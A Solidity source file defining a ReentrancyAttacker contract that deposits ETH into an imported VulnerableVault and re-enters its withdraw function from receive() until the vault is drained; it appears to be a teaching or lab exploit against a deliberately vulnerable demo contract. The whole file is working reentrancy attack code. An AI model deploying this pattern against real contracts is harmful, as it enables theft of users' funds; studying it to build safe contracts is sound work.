// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./VulnerableVault.sol";

contract ReentrancyAttacker {
VulnerableVault public immutable vault;

    constructor(address payable _vault) {
        vault = VulnerableVault(_vault);
    }

    function attack() external payable {
        require(msg.value > 0, "Need ETH");

        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
